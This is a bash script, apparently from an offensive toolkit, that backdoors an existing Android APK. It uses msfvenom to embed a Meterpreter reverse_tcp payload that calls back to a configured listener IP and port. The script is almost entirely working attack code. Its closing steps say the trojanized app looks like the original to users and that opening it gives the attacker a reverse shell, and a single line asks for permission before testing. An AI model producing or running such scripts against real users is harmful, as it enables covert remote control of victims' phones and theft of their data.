#!/bin/bash
################################################################################
# Example 3: Embed Payload in Existing APK
#
# This example shows how to inject a payload into an existing APK
# Advanced technique for backdooring applications
################################################################################

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
RESET='\033[0m'

print_info() { echo -e "${BLUE}[*]${RESET} $1"; }
print_success() { echo -e "${GREEN}[✓]${RESET} $1"; }
print_error() { echo -e "${RED}[✗]${RESET} $1"; }
print_warn() { echo -e "${YELLOW}[!]${RESET} $1"; }

# ============================================================================
# CONFIGURATION
# ============================================================================

# Original APK to backdoor
ORIGINAL_APK="${1:-../output/example_payload.apk}"

# Your local IP
LHOST="192.168.1.100"

# Listen port
LPORT="4444"

# Payload type
PAYLOAD="android/meterpreter/reverse_tcp"

# Output filename
OUTPUT_NAME="backdoored_app"

# ============================================================================
# FUNCTIONS
# ============================================================================

validate_apk() {
    local apk=$1

    if [ ! -f "$apk" ]; then
        print_error "File not found: $apk"
        return 1
    fi

    if [ "${apk##*.}" != "apk" ]; then
        print_error "Not an APK file: $apk"
        return 1
    fi

    return 0
}

# ============================================================================
# MAIN
# ============================================================================

main() {
    clear

    echo -e "${BLUE}"
    echo "╔════════════════════════════════════════════════════════════╗"
    echo "║  EXAMPLE 3: Embed Payload in APK                          ║"
    echo "╚════════════════════════════════════════════════════════════╝"
    echo -e "${RESET}"

    # Check dependencies
    if ! command -v msfvenom &> /dev/null; then
        print_error "msfvenom not found"
        exit 1
    fi

    # Validate input APK
    if ! validate_apk "$ORIGINAL_APK"; then
        print_error "Please provide a valid APK file"
        echo "Usage: $0 <path/to/app.apk>"
        exit 1
    fi

    # Create output directory
    mkdir -p ../output

    # Display configuration
    echo ""
    echo "Configuration:"
    echo "  Original APK: $ORIGINAL_APK"
    echo "  Size: $(du -h "$ORIGINAL_APK" | cut -f1)"
    echo "  Payload: $PAYLOAD"
    echo "  LHOST: $LHOST"
    echo "  LPORT: $LPORT"
    echo "  Output: ../output/${OUTPUT_NAME}.apk"
    echo ""

    # Confirmation
    read -p "Continue? (y/N) " -n 1 -r
    echo
    [[ ! $REPLY =~ ^[Yy]$ ]] && exit 0

    # Embed payload
    print_info "Embedding payload into APK..."
    print_info "This may take a minute..."
    echo ""

    if msfvenom -x "$ORIGINAL_APK" \
        -p "$PAYLOAD" \
        LHOST="$LHOST" \
        LPORT="$LPORT" \
        -a dalvik \
        --platform android \
        -o "../output/${OUTPUT_NAME}.apk" 2>&1; then

        echo ""
        print_success "Payload embedded successfully!"
        echo ""

        # Compare files
        if [ -f "../output/${OUTPUT_NAME}.apk" ]; then
            local original_size=$(du -h "$ORIGINAL_APK" | cut -f1)
            local backdoored_size=$(du -h "../output/${OUTPUT_NAME}.apk" | cut -f1)

            echo "Size Comparison:"
            echo "  Original: $original_size"
            echo "  Backdoored: $backdoored_size"
            echo ""

            echo "File Information:"
            echo "  Location: ../output/${OUTPUT_NAME}.apk"
            echo "  MD5: $(md5sum "../output/${OUTPUT_NAME}.apk" | cut -d' ' -f1)"
            echo ""

            print_success "Backdoored APK ready!"
        fi
    else
        print_error "Failed to embed payload"
        exit 1
    fi

    # Next steps
    echo ""
    echo "Next steps:"
    echo "  1. The backdoored APK looks like the original to users"
    echo "  2. Install it: adb install output/${OUTPUT_NAME}.apk"
    echo "  3. Set up Metasploit listener for reverse connection"
    echo "  4. When user opens the app, you get a reverse shell"
    echo ""
    print_warn "Remember: Only test with permission!"
    echo ""
}

main "$@"
